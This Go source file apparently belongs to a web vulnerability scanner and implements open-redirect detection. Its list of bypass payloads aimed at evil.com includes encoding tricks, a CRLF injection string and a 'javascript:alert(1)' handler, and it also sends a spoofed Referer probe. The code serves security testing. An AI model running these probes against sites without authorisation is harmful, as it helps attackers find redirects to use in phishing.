package webvuln

import (
	"context"
	"io"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

type openRedirectScanner struct{}

func NewOpenRedirectScanner() Scanner       { return &openRedirectScanner{} }
func (s *openRedirectScanner) Name() string { return "open_redirect" }

// redirectTargetParams are parameter names commonly used for redirects.
var redirectTargetParams = []string{
	"next", "redirect", "redirect_uri", "redirect_url", "redirecturl",
	"url", "return", "return_to", "returnto", "return_url", "returnurl",
	"login", "dest", "destination", "go", "goto", "r", "ref",
	"uri", "link", "location", "forward", "to", "rurl", "target",
	"checkout_url", "continue", "out", "view", "loginto", "image_url",
	"callback", "nav", "navigation", "page",
}

// redirectPayloads are the test values injected into redirect params.
var redirectPayloads = []string{
	"https://evil.com",
	"//evil.com",
	"//evil.com/",
	`\/\/evil.com`,
	`/\evil.com`,
	"https:evil.com",
	"https%3a//evil.com",
	"/%09/evil.com",      // tab bypass
	"//evil%E3%80%82com", // Unicode dot
	"//evil。com",         // Unicode full-stop
	"@evil.com",
	"////evil.com",
	"https://evil.com@legit.com",
	"https://legit.com.evil.com",
	"https://evil.com#https://legit.com",
	"//evil.com?https://legit.com",
	"/%2F/evil.com",
	"//%5cevil.com",
	"\r\nhttps://evil.com", // CRLF header injection combo
	"javascript:alert(1)",  // protocol handler redirect
	"//[::evil.com]",
	"http://evil.com",
	"http:evil.com",
	"http:////evil.com",
}

const redirectTestHost = "evil.com"

var redirectNoFollowClient = &http.Client{
	Timeout: 8 * time.Second,
	CheckRedirect: func(req *http.Request, via []*http.Request) error {
		return http.ErrUseLastResponse
	},
}

func (s *openRedirectScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 10)

	for _, ep := range endpoints {
		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint string) {
			defer wg.Done()
			defer func() { <-sem }()

			u, err := url.Parse(endpoint)
			if err != nil {
				return
			}

			params := u.Query()
			if len(params) == 0 {
				return
			}

			// Find redirect-likely params
			var targetParams []string
			for param := range params {
				lp := strings.ToLower(param)
				for _, tp := range redirectTargetParams {
					if strings.Contains(lp, tp) {
						targetParams = append(targetParams, param)
						break
					}
				}
			}

			// If no known redirect params, test all params (slower but thorough)
			if len(targetParams) == 0 {
				for param := range params {
					targetParams = append(targetParams, param)
				}
			}

			for _, param := range targetParams {
				for _, payload := range redirectPayloads {
					fuzzedURL := buildFuzzedURL(u, param, payload)
					hit, location, note := checkRedirectFull(ctx, fuzzedURL)
					if hit {
						mu.Lock()
						findings = append(findings, types.Finding{
							Type:  "open_redirect",
							Value: fuzzedURL,
							Meta: map[string]any{
								"parameter": param,
								"payload":   payload,
								"location":  location,
								"note":      note,
							},
						})
						mu.Unlock()
						logger.Info("webvuln: Open Redirect at %s param=%s → %s", endpoint, param, location)
						break
					}
				}
			}

			// Also check Referer-based redirect
			checkRefererRedirect(ctx, endpoint, &mu, &findings)
		}(ep)
	}

	wg.Wait()
	return findings
}

// checkRedirectFull checks both Location header and meta-refresh body redirects.
func checkRedirectFull(ctx context.Context, fuzzURL string) (bool, string, string) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, fuzzURL, nil)
	if err != nil {
		return false, "", ""
	}
	resp, err := redirectNoFollowClient.Do(req)
	if err != nil {
		return false, "", ""
	}
	defer resp.Body.Close()

	// Check Location header redirect
	if resp.StatusCode >= 300 && resp.StatusCode < 400 {
		location := resp.Header.Get("Location")
		if isRedirectToExternal(location) {
			return true, location, "header-redirect"
		}
	}

	// Check meta-refresh in body (HTTP 200 with meta redirect)
	if resp.StatusCode == http.StatusOK {
		body, err := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		if err != nil {
			return false, "", ""
		}
		bodyLow := strings.ToLower(string(body))
		// <meta http-equiv="refresh" content="0; url=https://evil.com">
		if idx := strings.Index(bodyLow, "meta http-equiv=\"refresh\""); idx != -1 {
			segment := bodyLow[idx:min(idx+200, len(bodyLow))]
			if strings.Contains(segment, redirectTestHost) {
				return true, segment, "meta-refresh"
			}
		}
	}
	return false, "", ""
}

// checkRefererRedirect tests if setting Referer: https://evil.com causes a redirect.
func checkRefererRedirect(ctx context.Context, endpoint string, mu *sync.Mutex, findings *[]types.Finding) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, endpoint, nil)
	if err != nil {
		return
	}
	req.Header.Set("Referer", "https://evil.com/login")
	resp, err := redirectNoFollowClient.Do(req)
	if err != nil {
		return
	}
	defer resp.Body.Close()

	if resp.StatusCode >= 300 && resp.StatusCode < 400 {
		location := resp.Header.Get("Location")
		if isRedirectToExternal(location) {
			mu.Lock()
			*findings = append(*findings, types.Finding{
				Type:  "open_redirect",
				Value: endpoint,
				Meta: map[string]any{
					"parameter": "Referer",
					"payload":   "https://evil.com/login",
					"location":  location,
					"note":      "referer-based redirect",
				},
			})
			mu.Unlock()
			logger.Info("webvuln: Open Redirect via Referer at %s → %s", endpoint, location)
		}
	}
}

func isRedirectToExternal(location string) bool {
	if location == "" {
		return false
	}
	lLow := strings.ToLower(location)
	return strings.Contains(lLow, redirectTestHost)
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
